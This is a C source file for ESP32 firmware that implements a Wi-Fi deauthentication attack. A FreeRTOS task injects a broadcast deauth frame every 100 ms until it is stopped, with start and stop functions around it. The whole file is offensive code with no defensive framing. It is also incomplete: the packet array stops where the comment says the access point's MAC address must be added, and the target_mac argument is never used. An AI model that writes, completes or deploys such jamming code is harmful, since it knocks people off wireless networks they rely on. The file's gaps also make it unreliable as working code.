#include "deauth.h"

TaskHandle_t deatuh_task_handler = NULL;
bool stop_deauth = false;

uint8_t deauth_packet[] = {
  0xc0, 0x00,
  0x00, 0x00,
  0xff, 0xff, 0xff, 0xff, 0xff, 0xff,
  0x47, 0x54, 0x50, 0x4c, // after this, you need to add mac address of AP 
};

void attack() {
  while (!stop_deauth) {
    if (xSemaphoreTake(wifi_mutex, portMAX_DELAY) == pdTRUE) {
      esp_err_t ret = esp_wifi_80211_tx(WIFI_IF_STA, deauth_packet, sizeof(deauth_packet), 0);
      xSemaphoreGive(wifi_mutex);
      if (ret != ESP_OK) {
        ESP_LOGE("ATTACK", "Failed to inject deatuh packet: %s", esp_err_to_name(ret));
      }
    }
    vTaskDelay(pdMS_TO_TICKS(100));
  }
  deatuh_task_handler = NULL;
}

void deauth_attack_start(uint8_t *target_mac) {
  if (deatuh_task_handler == NULL) {
    stop_deauth = false;
    BaseType_t result = xTaskCreate(
      (TaskFunction_t) attack,
      "deauth attack",
      4096,
      NULL,
      5,
      &deatuh_task_handler
    );

    if (result == pdPASS) {
      ESP_LOGI("ATTACK", "Deauth attack started");
    } else {
      ESP_LOGE("ATTACK", "Failed to start deauth attack");
    }

  } else {
    ESP_LOGI("ATTACK", "Deauth attack is already running");
  }
}

void deauth_attack_stop() {
  if (deatuh_task_handler != NULL) {
    stop_deauth = true;
    ESP_LOGI("ATTACK", "Deauth attack stopped");
  } else {
    ESP_LOGI("ATTACK", "Deauth task is not running");
  }
}
